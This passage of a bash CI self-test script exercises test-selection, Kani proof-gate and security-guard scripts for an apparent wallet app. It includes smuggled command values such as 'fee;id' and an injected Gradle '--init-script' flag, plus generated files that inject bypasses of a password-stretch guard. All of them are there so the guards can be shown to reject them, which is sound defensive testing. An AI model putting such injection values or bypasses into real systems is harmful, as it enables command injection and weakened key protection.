expect_scope "a file outside every module that a test reads" 'gradle=selected&gradle_args=:app:testDebugUnitTest --tests q.PinTest --fail-fast' data/pins.json
printf 'package q\nclass TreeTest {\n    @Test fun scans() { File("..").walkTopDown() }\n}\n' >"$tree/app/src/test/java/q/TreeTest.kt"
expect_scope "a source that a test scanning the tree reads" 'gradle_args=:tool:classes :app:testDebugUnitTest --tests q.TreeTest --fail-fast' \
    tool/src/main/kotlin/t/Tool.kt
# The real tree: the sign-call guard scans every module, so a source of a module that :app does not use selects it (#4448).
grep -q '^gradle_args=.*:app:testDebugUnitTest .*--tests app\.lensly\.ui\.flow\.GuardedDecodeSitesTest ' \
    <<<"$(python3 -I "$scope" --files 2>/dev/null <<<tools/registry-pack/src/main/kotlin/app/lensly/tools/registrypack/Main.kt)" ||
    fail "scope.py did not select GuardedDecodeSitesTest for a source of tools/registry-pack"

# Kani: a changed islands source selects its module and the modules that use it; any other islands file selects every module.
printf 'pub fn fee() {}\n' >"$tree/islands/src/fee.rs"
printf 'pub fn call() { crate::fee::fee() }\n' >"$tree/islands/src/jni.rs"
printf 'pub fn other() {}\n' >"$tree/islands/src/vault.rs"
expect_scope "a source of one island" 'kani=fee jni' islands/src/fee.rs
expect_scope "a source no island uses" 'kani=vault' docs/a.md islands/src/vault.rs
expect_scope "the islands manifest" 'kani=' islands/src/fee.rs islands/Cargo.toml
expect_scope "the crate root" 'kani=' islands/src/lib.rs
expect_scope "the gate list" 'kani=' islands/src/fee.rs islands/kani-gate.txt
expect_scope "the Kani gate script" 'kani=' islands/src/fee.rs scripts/ci/kani-gate.sh
# kani-gate.sh source: the proofs written in a module are the harnesses kani-gate.txt names for it.
ksrc=$work/kani-source
mkdir -p "$ksrc/src"
printf 'mod proofs {\n    #[kani::proof]\n    #[kani::unwind(3)]\n    fn first() {}\n    #[kani::proof]\n    fn second() {}\n    fn helper() {}\n}\n' >"$ksrc/src/fee.rs"
printf 'gate fee::proofs::first\nnightly fee::proofs::second\ngate feeder::proofs::third\n' >"$ksrc/kani-gate.txt"
"$root/scripts/ci/kani-gate.sh" source "$ksrc" fee >/dev/null 2>&1 || fail "kani-gate.sh source rejected a module whose proofs are the named harnesses"
printf 'gate fee::proofs::first\n' >"$ksrc/kani-gate.txt"
expect_fail "a proof that kani-gate.txt does not name" "$root/scripts/ci/kani-gate.sh" source "$ksrc" fee
printf 'gate fee::proofs::first\nnightly fee::proofs::second\ngate fee::proofs::gone\n' >"$ksrc/kani-gate.txt"
expect_fail "a named harness with no proof in the source" "$root/scripts/ci/kani-gate.sh" source "$ksrc" fee
expect_fail "a module with no source file" "$root/scripts/ci/kani-gate.sh" source "$ksrc" absent
expect_fail "a module name that is not a name" env CI_KANI_MODULES='fee;id' "$root/scripts/ci/run-step.sh" kani
# The selections reach run-step.sh as words of a fixed shape: anything else stops the step before a guard or Gradle runs.
expect_fail "a guard name that is not a name" env CI_GUARDS='mnemonics;id' "$root/scripts/ci/run-step.sh" guards
expect_fail "a Gradle flag in the selection" env CI_GRADLE_ARGS=':app:test --init-script x.gradle' "$root/scripts/ci/run-step.sh" selected
expect_fail "an empty Gradle selection" env CI_GRADLE_ARGS='' "$root/scripts/ci/run-step.sh" selected
# --- check_ci requires the scope step, and the workflow may skip a step only on an explicit no from it.
mutate ci.yml '.jobs.checks.steps |= map(select(.id != "scope"))'
expect_environment_error "checks without the scope step" 'scripts/ci/scope.py'
mutate ci.yml '(.jobs.checks.steps[] | select(.name == "Lean") | .if) = "steps.scope.outputs.lean_run == '"'"'true'"'"'"'
expect_environment_error "a step that runs only on a yes from the scope step" 'skips when the scope step gave no answer'

# --- islands-needed.sh: Kani runs when a file under islands/ changed, and when the base or the diff cannot be trusted.
islands_needed=$root/scripts/ci/islands-needed.sh
expect_kani() {
    # expect_kani <true|false> <name> <changed file>...
    local want=$1 name=$2 got
    shift 2
    got=$(printf '%s\n' "$@" | "$islands_needed" --files 2>/dev/null) || got="the script failed"
    [ "$got" = "$want" ] || fail "islands-needed.sh said '$got' for $name, not $want"
}
expect_kani true "a file of the islands" islands/src/fee.rs islands/Cargo.lock
expect_kani false "no file of the islands" app/src/main/java/app/lensly/Foo.kt scripts/ci/check-mnemonics.sh
expect_kani true "the Kani step script alone" scripts/ci/run-step.sh
expect_kani false "an empty list"
expect_kani false "a Lean file alone" islands/lean/Amounts.lean
expect_kani false "a Markdown file under islands alone" islands/README.md
expect_kani true "a Lean file with a Rust file" islands/lean/X.lean islands/src/batch_sum.rs
expect_kani true "the nightly harness list" islands/kani-nightly.txt
expect_kani true "the islands manifest" islands/Cargo.toml
expect_kani true "the scope script itself" scripts/ci/islands-needed.sh
expect_kani true "the workflow file" .github/workflows/ci.yml
expect_kani true "the script that picks the harnesses" scripts/ci/scope.py
expect_kani true "the Kani gate checks" scripts/ci/kani-gate.sh
[ "$("$islands_needed" 0000000000000000000000000000000000000001 2>/dev/null)" = true ] || fail "islands-needed.sh did not run Kani when the diff failed"
[ "$("$islands_needed" 2>/dev/null)" = true ] || fail "islands-needed.sh did not run Kani with no base commit"
# The workflow passes a base commit, so the git diff path runs: a real repository with one islands/src change and one docs change (#2596).
scope_repo=$work/scope-repo
rm -rf "$scope_repo"
mkdir -p "$scope_repo/scripts/ci" "$scope_repo/islands/src" "$scope_repo/docs"
cp "$islands_needed" "$scope_repo/scripts/ci/islands-needed.sh"
echo 'pub fn f() {}' >"$scope_repo/islands/src/x.rs"
echo 'notes' >"$scope_repo/docs/notes.md"
git init -q "$scope_repo"
scope_commit() { git -C "$scope_repo" add -A && git -C "$scope_repo" -c user.name=selftest -c user.email=selftest@example.invalid -c commit.gpgsign=false commit -q -m "$1"; }
scope_commit base
scope_base=$(git -C "$scope_repo" rev-parse HEAD)
echo 'pub fn g() {}' >>"$scope_repo/islands/src/x.rs"
scope_commit "an islands change"
[ "$("$scope_repo/scripts/ci/islands-needed.sh" "$scope_base" 2>/dev/null)" = true ] || fail "islands-needed.sh did not run Kani for an islands/src change against its base"
scope_base=$(git -C "$scope_repo" rev-parse HEAD)
echo 'more notes' >>"$scope_repo/docs/notes.md"
scope_commit "a docs change"
[ "$("$scope_repo/scripts/ci/islands-needed.sh" "$scope_base" 2>/dev/null)" = false ] || fail "islands-needed.sh ran Kani for a docs-only change against its base"

# --- kani-gate.sh extra: a change to islands/src/<module>.rs runs the module's nightly harnesses of at most 240 s (#2615, #2616).
mkdir -p "$work/extra"
printf '# time fee::proofs::quick 30\n# time fee::proofs::edge 240\n# time fee::proofs::slow 241\nfee::proofs::quick\nfee::proofs::edge\nfee::proofs::slow\nfee::proofs::unrecorded\nfeeder::proofs::quick\n' >"$work/extra/kani-nightly.txt"
extra_out=$("$root/scripts/ci/kani-gate.sh" extra "$work/extra" fee 2>&1) || fail "kani-gate.sh extra failed: $extra_out"
for want in 'run fee::proofs::quick' 'run fee::proofs::edge' 'slow fee::proofs::slow' 'slow fee::proofs::unrecorded'; do
    grep -qxF -- "$want" <<<"$extra_out" || fail "kani-gate.sh extra did not answer '$want': $(tr '\n' ' ' <<<"$extra_out")"
done
grep -q 'feeder' <<<"$extra_out" && fail "kani-gate.sh extra answered for feeder, a module that was not named"
grep -q '^gate coverage::proofs::' "$root/islands/kani-gate.txt" \
    || fail "the coverage rule runs no coverage proof in pr-ok (#2615)"
grep -q '^nightly coverage::proofs::' "$root/islands/kani-gate.txt" \
    && fail "a coverage proof is nightly-only in pr-ok (#2615)"
# --- kani-gate.sh: the harnesses cargo kani lists must be exactly the ones islands/kani-gate.txt commits, and the nightly and heavy
# lists must name the classes it gives them (#2596). Each fixture copies the committed files and changes one thing.
kg=$root/scripts/ci/kani-gate.sh
kg_fixture() {
    rm -rf "$work/gate"
    mkdir -p "$work/gate/islands"
    cp "$root/islands/kani-gate.txt" "$root/islands/kani-nightly.txt" "$root/islands/kani-heavy.txt" "$work/gate/islands/" 2>/dev/null || fail "islands/kani-gate.txt, kani-nightly.txt or kani-heavy.txt is missing"
    awk '$1 ~ /^(gate|nightly|heavy)$/ { print $2 }' "$work/gate/islands/kani-gate.txt" >"$work/gate/listed" 2>/dev/null || true
}
kg_check() { "$kg" check "$work/gate/islands" "$work/gate/listed"; }
kg_drop() { grep -vxF -- "$1" "$work/gate/listed" >"$work/gate/listed.new" || true; mv "$work/gate/listed.new" "$work/gate/listed"; }
gate_name=$(awk '$1 == "gate" { print $2; exit }' "$root/islands/kani-gate.txt" 2>/dev/null || true)
kg_fixture
expect_pass "the committed gate file agrees with the nightly and heavy lists" kg_check
kg_fixture
kg_drop "$gate_name"
expect_fail "a harness that cargo kani no longer lists" kg_check
kg_fixture
printf '%s\n' "fee::proofs::a_new_harness" >>"$work/gate/listed"
expect_fail "a harness that cargo kani lists and the gate file does not commit" kg_check
kg_fixture
printf '%s\n' "$gate_name" >>"$work/gate/islands/kani-heavy.txt"
expect_fail "a gate harness moved into kani-heavy.txt" kg_check
kg_fixture
printf '%s\n' "$gate_name" >>"$work/gate/islands/kani-nightly.txt"
expect_fail "a gate harness moved into kani-nightly.txt" kg_check

# --- kani-gate.sh watch and low: the least free memory of the runner (kB of MemAvailable), and a warning below 2 GB (#2579).
printf '%s\n' 1500000 >"$work/free-low"
printf '%s\n' 6000000 >"$work/free-high"
[[ "$("$kg" low "$work/free-low" 2>&1)" == *'::warning::'* ]] || fail "kani-gate.sh low did not warn below 2 GB of free memory"
[[ "$("$kg" low "$work/free-high" 2>&1)" != *'::warning::'* ]] || fail "kani-gate.sh low warned at 6 GB of free memory"
expect_pass "no free-memory file, as on macOS" "$kg" low "$work/no-such-file"
sleep 1 &
watched=$!
"$kg" watch "$watched" "$work/free-seen" || fail "kani-gate.sh watch failed"
if [ -r /proc/meminfo ]; then
    if kill -0 "$watched" 2>/dev/null; then fail "kani-gate.sh watch returned while its process still ran"; fi
    grep -q -x -E '[0-9]+' "$work/free-seen" 2>/dev/null || fail "kani-gate.sh watch wrote no free-memory figure"
fi
wait "$watched"

# --- kani-gate.sh budget: the gate's cargo kani call took 605 to 627 s before three harnesses moved to nightly, over the 540 s budget.
expect_fail "a gate call of 605 s, over its 540 s budget" "$kg" budget 605 540
expect_pass "a gate call of 380 s, within its 540 s budget" "$kg" budget 380 540

# --- check-vault-entry-callers.sh: each case is a fixture tree with its own allowlist and sources (FS-655).
callers=$root/scripts/ci/check-vault-entry-callers.sh
vault_tree() {
    # vault_tree <entry lines>: a fresh tree whose allowlist has a header that names two packages, and the entry lines.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/scripts/ci"
    printf '%s\n' "# Fixture header." "#   shared/src/main/java/app/lensly/core/qr/" "#   lumio/src/main/java/app/lumio/data/" "$1" \
        >"$work/tree/scripts/ci/vault-entry-callers.txt"
    : >"$work/tree/scripts/ci/vault-entry-exemptions.txt"
}
vault_source() {
    # vault_source <path> <source text>: one source file of the fixture tree.
    mkdir -p "$work/tree/$(dirname "$1")"
    printf '%s\n' "$2" >"$work/tree/$1"
}
expect_error_naming() {
    # expect_error_naming <name> <path> <command...>: the guard rejects, and its error names the path.
    local name=$1 path=$2 output
    shift 2
    if output=$("$@" 2>&1); then
        fail "$name was accepted"
    elif ! grep -q "error:.*$path" <<<"$output"; then
        fail "$name was rejected without naming $path: $output"
    fi
}
vault_tree 'app/src/main/java/A.kt # the owner flow'
vault_source app/src/main/java/A.kt 'fun a(holder: Holder) = holder.vault.wipe()'
expect_pass "a listed caller" "$callers" "$work/tree"
vault_source app/src/main/java/B.kt 'fun b(holder: Holder, p: CharArray) = holder.vault.unlock(p)'
expect_error_naming "an extra caller" app/src/main/java/B.kt "$callers" "$work/tree"
vault_tree ''
vault_source app/src/main/java/C.kt 'fun c(biometric: Biometric, holder: Holder) = biometric.unlock(holder.vault)'
vault_source app/src/main/java/D.kt '// holder.vault.wipe() runs only after the App Password is checked'
vault_source app/src/main/java/E.kt 'fun e(slot: Slot) = slot.state.recordedFailures'
expect_pass "another receiver, a call in a comment and a field read" "$callers" "$work/tree"
vault_tree ''
vault_source shared/src/test/java/app/lensly/T.kt 'fun t(vault: Vault) = vault.wipe()'
expect_pass "a test source set" "$callers" "$work/tree"
vault_source lumio/src/debug/java/app/lumio/DebugCaller.kt 'fun d(vault: Vault, p: CharArray) = vault.unlock(p)'
expect_error_naming "a caller in a debug source set" lumio/src/debug/java/app/lumio/DebugCaller.kt "$callers" "$work/tree"
vault_tree ''
vault_source app/src/main/java/F.kt 'fun f(dir: File, keys: KeystoreBackend) = FailureStore(dir, keys)'
expect_error_naming "a FailureStore built outside the vault" app/src/main/java/F.kt "$callers" "$work/tree"
vault_tree ''
vault_source app/src/main/java/G.kt 'fun g(slot: Slot) = slot.store.recordLimits(slot.state, null, 3, clock)'
expect_error_naming "a failure store mutator outside the vault" app/src/main/java/G.kt "$callers" "$work/tree"
vault_tree 'app/src/main/java/app/lensly/Gate.kt # the gate'
vault_source app/src/main/AndroidManifest.xml '<manifest xmlns:android="http://schemas.android.com/apk/res/android"><application><activity android:name=".Gate" android:exported="true"/></application></manifest>'
vault_source app/src/main/java/app/lensly/Gate.kt 'package app.lensly
class Gate(private val holder: Holder) { fun wipe() = holder.vault.wipe() }'
expect_error_naming "a listed caller that is an exported activity" app/src/main/java/app/lensly/Gate.kt "$callers" "$work/tree"
vault_source app/src/main/AndroidManifest.xml '<manifest xmlns:android="http://schemas.android.com/apk/res/android"><application><activity android:name=".Gate" android:exported="false"><intent-filter/></activity></application></manifest>'
expect_pass "a listed caller whose activity is not exported" "$callers" "$work/tree"
vault_tree 'shared/src/main/java/app/lensly/core/qr/Scan.kt # a scan'
vault_source shared/src/main/java/app/lensly/core/qr/Scan.kt 'fun s(holder: Holder) = holder.vault.wipe()'
expect_error_naming "a listed caller in a QR package" shared/src/main/java/app/lensly/core/qr/Scan.kt "$callers" "$work/tree"
vault_tree 'app/src/main/java/Gone.kt # removed'
expect_error_naming "an entry that calls nothing" app/src/main/java/Gone.kt "$callers" "$work/tree"
vault_tree 'app/src/main/java/A.kt'
vault_source app/src/main/java/A.kt 'fun a(holder: Holder) = holder.vault.wipe()'
expect_error_naming "an entry with no reason" scripts/ci/vault-entry-callers.txt "$callers" "$work/tree"
vault_tree ''
vault_source app/src/main/java/H.kt 'fun h(v: Vault) { val g: Vault = v; g.wipe() }'
expect_error_naming "a wipe on a receiver declared as Vault" app/src/main/java/H.kt "$callers" "$work/tree"
vault_tree ''
vault_source app/src/main/java/J.kt 'class J(v: Vault, attachment: SessionAttachment?) { fun j() = attachment?.wipe() }'
expect_pass "a wipe on a receiver of another class in a file that names Vault" "$callers" "$work/tree"
vault_tree ''
vault_source app/src/main/java/I.kt 'fun i(vault: Vault) = vault.finishPendingWipe()'
expect_error_naming "finishPendingWipe called outside the vault" app/src/main/java/I.kt "$callers" "$work/tree"
vault_tree 'app/src/main/java/B.kt # the App Password check'
vault_source app/src/main/java/B.kt 'object AppPassword { fun check(holder: Holder) = holder.vault.verify(holder.password) }'
vault_source app/src/main/AndroidManifest.xml '<manifest xmlns:android="http://schemas.android.com/apk/res/android"><application><activity android:name=".Entry" android:exported="true"/></application></manifest>'
vault_source app/src/main/java/A.kt 'class Entry : Activity() { fun onCreate(holder: Holder) = AppPassword.check(holder) }'
expect_error_naming "an exported activity that names a class of a listed caller" app/src/main/java/A.kt "$callers" "$work/tree"
printf '%s\n' 'app/src/main/java/A.kt # reviewed' >"$work/tree/scripts/ci/vault-entry-exemptions.txt"
expect_error_naming "an exemption outside a debug source set" scripts/ci/vault-entry-exemptions.txt "$callers" "$work/tree"
vault_tree 'app/src/debug/java/B.kt # the App Password check'
vault_source app/src/debug/java/B.kt 'object AppPassword { fun check(holder: Holder) = holder.vault.verify(holder.password) }'
vault_source app/src/debug/AndroidManifest.xml '<manifest xmlns:android="http://schemas.android.com/apk/res/android"><application><activity android:name=".Entry" android:exported="true"/></application></manifest>'
vault_source app/src/debug/java/A.kt 'class Entry : Activity() { fun onCreate(holder: Holder) = AppPassword.check(holder) }'
printf '%s\n' 'app/src/debug/java/A.kt # debug only' >"$work/tree/scripts/ci/vault-entry-exemptions.txt"
expect_pass "a reviewed exemption in a debug source set" "$callers" "$work/tree"
expect_pass "the repository sources" "$callers"

# --- check-unlock-stretch.sh: small vaults and variants of the real file, each with its verdict (FS-655).
stretch_guard=$root/scripts/ci/check-unlock-stretch.sh
stretch_base() {
    # stretch_base <call lines> <member lines> <top-level lines>: a small vault that passes, with the three parts added at their places.
    printf '%s\n' \
        'class Vault {' \
        '    private suspend fun checkPasswordLocked(password: CharArray): Checked {' \
        '        val token = checkFailureStateLocked()' \
        '        val key = withContext(Dispatchers.Default) { unlockSoftKey(token, password) }' \
        "$1" \
        '        return Checked.Refused' \
        '    }' \
        '    private fun checkFailureStateLocked(): FailureCheck =' \
        '        FailureCheck.Counted(FailureChecked.count(header))' \
        '    private fun unlockSoftKey(token: FailureChecked, password: CharArray): ByteArray =' \
        '        deriveSoftKey(password, token.header.salt, token.header.kdf)' \
        '    private fun unlockSoftKey(refused: FailureCheck.Refused): ByteArray =' \
        '        deriveSoftKey(CALIBRATION_PASSWORD.toCharArray(), refused.header.salt, refused.header.kdf)' \
        '    private fun deriveSoftKey(password: CharArray, salt: ByteArray, kdf: KdfParams): ByteArray =' \
        '        argon2(password, salt, kdf)' \
        '    private fun createLocked(password: CharArray): Checked {' \
        '        deriveSoftKey(password, salt, kdf)' \
        '        return Checked.Erased' \
        '    }' \
        '    private fun unlockWithVaultKey(vaultKey: ByteArray, side: Int): OpenGate = OpenGate.KeyOnly(vaultKey, side)' \
        '    private class FailureChecked private constructor(val header: VaultHeader) {' \
        '        companion object {' \
        '            fun count(header: VaultHeader): FailureChecked = FailureChecked(header)' \
        '        }' \
        '    }' \
        "$2" \
        '}' \
        "$3"
}
stretch_case() {
    # stretch_case <name> <expected text> <call lines> <member lines> <top-level lines>: the guard must reject the vault, naming the text.
    stretch_base "$3" "$4" "$5" >"$work/Vault.kt"
    expect_error_naming "$1" "$2" "$stretch_guard" "$work/Vault.kt"
}
stretch_base '' '' '' >"$work/Vault.kt"
expect_pass "a small vault whose only stretch is unlockSoftKey, with the raw stretch in creation" "$stretch_guard" "$work/Vault.kt"
stretch_case "a raw stretch in checkPasswordLocked" "named in fun checkPasswordLocked" \
    '        deriveSoftKey(password, salt, kdf)' '' ''
stretch_case "a helper the unlock path calls by a bare name" "named in fun leakBare" \
    '        leakBare(password)' '    private fun leakBare(password: CharArray): ByteArray = deriveSoftKey(password, salt, kdf)' ''
stretch_case "a helper the unlock path calls with this." "named in fun leakHelper" \
    '        val leak = this.leakHelper(password)' '    private fun leakHelper(password: CharArray): ByteArray = deriveSoftKey(password, salt, kdf)' ''
stretch_case "a top-level function that stretches" "named in fun leakTop" \
    '        leakTop(password)' '' 'private fun leakTop(password: CharArray): ByteArray = argon2(password, salt, kdf)'
stretch_case "a lambda-valued property that stretches" "named in prop leakProp" \
    '        leakProp(password)' '    private val leakProp: (CharArray) -> ByteArray = { p -> deriveSoftKey(p, salt, kdf) }' ''
stretch_case "a companion function that stretches" "named in fun leakCo" \
    '        leakCo(password)' '    companion object {
        fun leakCo(password: CharArray): ByteArray = deriveSoftKey(password, salt, kdf)
    }' ''
stretch_case "an annotated function that stretches" "named in fun leakAnn" \
    '        leakAnn(password)' '    @Suppress("unused") private fun leakAnn(password: CharArray): ByteArray = deriveSoftKey(password, salt, kdf)' ''
stretch_case "a second unlockSoftKey that takes a raw password" "unlockSoftKey takes CharArray first" \
    '        unlockSoftKey(password)' '    private fun unlockSoftKey(password: CharArray): ByteArray = deriveSoftKey(password, salt, kdf)' ''
stretch_case "a stretch inside a string template" "named in fun checkPasswordLocked" \
    '        val note = "${deriveSoftKey(password, salt, kdf)}"' '' ''
stretch_case "a reference to the raw stretch" "named in fun checkPasswordLocked" \
    '        val stretch = ::deriveSoftKey' '' ''
stretch_case "a local function that stretches" "named in fun local" \
    '        fun local(p: CharArray): ByteArray = deriveSoftKey(p, salt, kdf)' '' ''
stretch_case "an init block that stretches" "named in fun init" \
    '' '    init { deriveSoftKey(password, salt, kdf) }' ''
stretch_case "a non-unlock function reached from the unlock path" "rekeyLocked is reached from checkPasswordLocked" \
    '        rekeyLocked(password)' '    private fun rekeyLocked(password: CharArray): Checked = Checked.Erased' ''
stretch_case "a second FailureChecked construction" "FailureChecked( is called 2 time" \
    '' '    private fun other(): FailureChecked = FailureChecked(header)' ''
stretch_case "FailureChecked.count called outside checkFailureStateLocked" "FailureChecked.count( must be called exactly once" \
    '' '    private fun other2(): FailureChecked = FailureChecked.count(header)' ''
stretch_base '' '' '' | sed 's/ private constructor(/(/' >"$work/Vault.kt"
expect_error_naming "a FailureChecked constructor that is not private" "constructor of FailureChecked must be private" "$stretch_guard" "$work/Vault.kt"
stretch_base '' '' '' | grep -v 'unlockSoftKey(token, password)' >"$work/Vault.kt"
expect_error_naming "an unlock path that never reaches unlockSoftKey" "checkPasswordLocked does not reach unlockSoftKey" "$stretch_guard" "$work/Vault.kt"
stretch_base '' '' '' | sed 's/checkPasswordLocked/checkOther/g' >"$work/Vault.kt"
expect_error_naming "a vault without checkPasswordLocked" "checkPasswordLocked is not declared" "$stretch_guard" "$work/Vault.kt"
stretch_base '' '' '' | sed 's/unlockSoftKey/unlockOther/g' >"$work/Vault.kt"
expect_error_naming "a vault without unlockSoftKey" "unlockSoftKey is not declared" "$stretch_guard" "$work/Vault.kt"
stretch_base '        // deriveSoftKey(password, salt, kdf) is reached only through unlockSoftKey' '' '' >"$work/Vault.kt"
expect_pass "a comment that names a stretch" "$stretch_guard" "$work/Vault.kt"
stretch_base '        val note = "deriveSoftKey and rekeyLocked are named here as plain text"' '' '' >"$work/Vault.kt"
expect_pass "plain string text that names a stretch" "$stretch_guard" "$work/Vault.kt"
# Rule (e): OpenGate.KeyOnly is constructed exactly once, inside unlockWithVaultKey.
stretch_base '' '' '' | sed 's/unlockWithVaultKey/unlockOther/' >"$work/Vault.kt"
expect_error_naming "a KeyOnly built outside unlockWithVaultKey" "OpenGate.KeyOnly( is constructed outside unlockWithVaultKey" \
    "$stretch_guard" "$work/Vault.kt"
stretch_case "a second KeyOnly construction" "OpenGate.KeyOnly( is constructed 2 time" \
    '' '    private fun other(vaultKey: ByteArray, side: Int): OpenGate = OpenGate.KeyOnly(vaultKey, side)' ''
stretch_case "a KeyOnly constructor reference passed as a value outside unlockWithVaultKey" "KeyOnly is referenced as a constructor" \
    '' '    private fun viaValue(k: ByteArray): OpenGate = pass(::KeyOnly, k)' ''
stretch_base '' '' '' | sed 's/OpenGate\.KeyOnly(vaultKey, side)$/OpenGate.KeyOnly(vaultKey, side) ?: OpenGate::KeyOnly/' >"$work/Vault.kt"
expect_error_naming "a KeyOnly constructor reference inside unlockWithVaultKey" "KeyOnly is referenced as a constructor" \
    "$stretch_guard" "$work/Vault.kt"
stretch_case "a KeyOnly named in a string template" "KeyOnly is named in a string template" \
    '' '    private fun describeGate(k: ByteArray, s: Int): String = "${OpenGate.KeyOnly(k, s)}"' ''

# The real vault, and variants of it. Each variant injects one bypass the guard must reject; the anchors must each occur once.
python3 -I - "$root/vault/src/main/java/app/lensly/core/vault/Vault.kt" "$work/mutants" <<'PY'
import pathlib
import sys

base = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
out = pathlib.Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)
CALL_MARK = "        val counted = token.counted\n"
HELPER_MARK = "    /** The wrong try that [counted] holds"
CLASS_MARK = "    private companion object {\n"
STRETCH = "deriveSoftKey(password, ByteArray(16), KdfParams(0, 0, 0))"


def once(text, mark):
    assert text.count(mark) == 1, f"the anchor occurs {text.count(mark)} times: {mark!r}"
    return text


def add_call(text, line):
    once(text, CALL_MARK)
    return text.replace(CALL_MARK, CALL_MARK + line + "\n", 1)


def add_helper(text, src):
    once(text, HELPER_MARK)
    return text.replace(HELPER_MARK, src + "\n" + HELPER_MARK, 1)


mutants = {
    "v1_this_prefix": add_helper(add_call(base, "        val leak = this.leakHelper(password)"),
                                 "    private fun leakHelper(password: CharArray): ByteArray = " + STRETCH),
    "v2_toplevel": add_call(base, "        val leak = leakTop(password)")
    + "\nprivate fun leakTop(password: CharArray): ByteArray = " + STRETCH.replace("deriveSoftKey", "argon2") + "\n",
    "v3_lambda_property": add_helper(add_call(base, "        val leak = leakProp(password)"),
                                     "    private val leakProp: (CharArray) -> ByteArray = { p -> "
                                     + STRETCH.replace("password", "p") + " }"),
    "v4_companion": add_call(once(base, CLASS_MARK).replace(
        CLASS_MARK, CLASS_MARK + "        fun leakCo(password: CharArray): ByteArray = " + STRETCH + "\n", 1),
        "        val leak = leakCo(password)"),
    "v5_annotated": add_call(add_helper(base, '    @Suppress("unused") private fun leakAnn(password: CharArray): ByteArray = ' + STRETCH),
                             "        val leak = leakAnn(password)"),
    "v6_overload": add_call(add_helper(base, "    private fun unlockSoftKey(password: CharArray): ByteArray = " + STRETCH),
                            "        val leak = unlockSoftKey(password)"),
    "p1_direct": add_call(base, "        val leak = " + STRETCH),
    "p2_bare_helper": add_helper(add_call(base, "        val leak = leakBare(password)"),
                                 "    private fun leakBare(password: CharArray): ByteArray = " + STRETCH),
    "accept_comment": add_call(base, "        // " + STRETCH + " is what the unlock path reaches, through unlockSoftKey only"),
    "accept_plain_string": add_call(base, '        val note = "deriveSoftKey and rekeyLocked are named here as plain text"'),
}
for name, text in mutants.items():
    (out / (name + ".kt")).write_text(text, encoding="utf-8")
PY
expect_error_naming "the real vault with a helper that stretches, called with this." "named in fun leakHelper" \
    "$stretch_guard" "$work/mutants/v1_this_prefix.kt"
expect_error_naming "the real vault with a top-level function that stretches" "named in fun leakTop" \
    "$stretch_guard" "$work/mutants/v2_toplevel.kt"
expect_error_naming "the real vault with a lambda-valued property that stretches" "named in prop leakProp" \
    "$stretch_guard" "$work/mutants/v3_lambda_property.kt"
expect_error_naming "the real vault with a companion function that stretches" "named in fun leakCo" \
    "$stretch_guard" "$work/mutants/v4_companion.kt"
expect_error_naming "the real vault with an annotated function that stretches" "named in fun leakAnn" \
    "$stretch_guard" "$work/mutants/v5_annotated.kt"
expect_error_naming "the real vault with a second unlockSoftKey that takes a raw password" "unlockSoftKey takes CharArray first" \
    "$stretch_guard" "$work/mutants/v6_overload.kt"
expect_error_naming "the real vault with a direct raw stretch in checkPasswordLocked" "named in fun checkPasswordLocked" \
    "$stretch_guard" "$work/mutants/p1_direct.kt"
expect_error_naming "the real vault with a bare helper that stretches" "named in fun leakBare" \
    "$stretch_guard" "$work/mutants/p2_bare_helper.kt"
expect_pass "the real vault with a comment that names the stretch" "$stretch_guard" "$work/mutants/accept_comment.kt"
expect_pass "the real vault with plain string text that names the stretch" "$stretch_guard" "$work/mutants/accept_plain_string.kt"
expect_pass "the repository vault" "$stretch_guard"
# --- check-key-access-callers.sh: each case is a fresh fixture tree with its own allowlist (FS-657, properties 3 and 4).
key_callers=$root/scripts/ci/check-key-access-callers.sh
key_tree() {
    # key_tree <entry lines>: a fresh tree whose allowlist has a header and the entry lines.
    rm -rf "$work/tree"
    mkdir -p "$work/tree/scripts/ci"
    printf '%s\n' "# Fixture header." "$1" >"$work/tree/scripts/ci/key-access-callers.txt"
}
key_source() {
    # key_source <path> <source text>: one source file of the fixture tree.
    mkdir -p "$work/tree/$(dirname "$1")"
    printf '%s\n' "$2" >"$work/tree/$1"
}
key_fail() {
    # key_fail <name> <path> <source text>: the guard rejects the file, and its error names the file.
    key_tree ''
    key_source "$2" "$3"
    expect_error_naming "$1" "$2" "$key_callers" "$work/tree"
}
key_pass() {
    # key_pass <name> <path> <source text>: the guard accepts the file.
    key_tree ''
    key_source "$2" "$3"
    expect_pass "$1" "$key_callers" "$work/tree"
}
key_rule() {
    # key_rule <rule> <path> <source text>: the fixture is rejected with the rule on, and accepted once that rule alone is skipped.
    key_tree ''
    key_source "$2" "$3"
    expect_error_naming "rule $1 rejects its fixture" "$2" "$key_callers" "$work/tree"
    expect_pass "skipping rule $1 accepts its fixture" env KEY_ACCESS_GUARD_SKIP_RULE="$1" "$key_callers" "$work/tree"
}
# One fixture per rule, each made to trip that rule alone, so the isolation check above proves each rule is needed.
key_rule raw-key app/src/main/java/app/lensly/app/R1.kt 'fun r1(k: Keys, p: Path) = k.withPrivateKey(c, p) { it }'
key_rule keyaccess-supertype app/src/main/java/app/lensly/app/S1.kt 'class S1(private val seed: ByteArray) : KeyAccess {'
key_rule keyaccess-return app/src/main/java/app/lensly/app/T1.kt 'fun keysOf(id: String): KeyAccess = unscoped(id)'
key_rule keyaccess-new app/src/main/java/app/lensly/app/N1.java $'class N1 {\n    Object o() { return new KeyAccess() {}; }\n}'
key_rule holder-construct app/src/main/java/app/lensly/app/H1.kt 'fun h1(seed: ByteArray) = WalletKeyAccess(seed)'
key_rule alias app/src/main/java/app/lensly/app/A1.kt 'import app.airvault.core.signer.KeyAccess as KA'
key_rule chain-primitive chains/evm/signer/src/main/kotlin/app/lensly/core/evm/P1.kt 'fun p1(hash: ByteArray, k: Any) = ECKeyPair.create(k)'
key_rule chain-secp256k1 chains/evm/signer/src/main/kotlin/app/lensly/core/evm/S2.kt 'fun s2(h: ByteArray, k: ByteArray) = Secp256k1.sign(h, k)'
key_rule chain-library chains/evm/signer/src/main/kotlin/app/lensly/core/evm/L1.kt 'import org.web3j.crypto.Credentials'
key_rule keyaccess-cast chains/bitcoin/signer/src/main/kotlin/app/lensly/core/btc/X1.kt 'fun x1(keys: PublicKeyAccess, p: Path, d: ByteArray) = (keys as KeyAccess).signEcdsaSecp256k1(p, d)'
# keyaccess-cast (#2658): every form of a cast or a type test that turns the Bitcoin review's PublicKeyAccess back into signing keys.
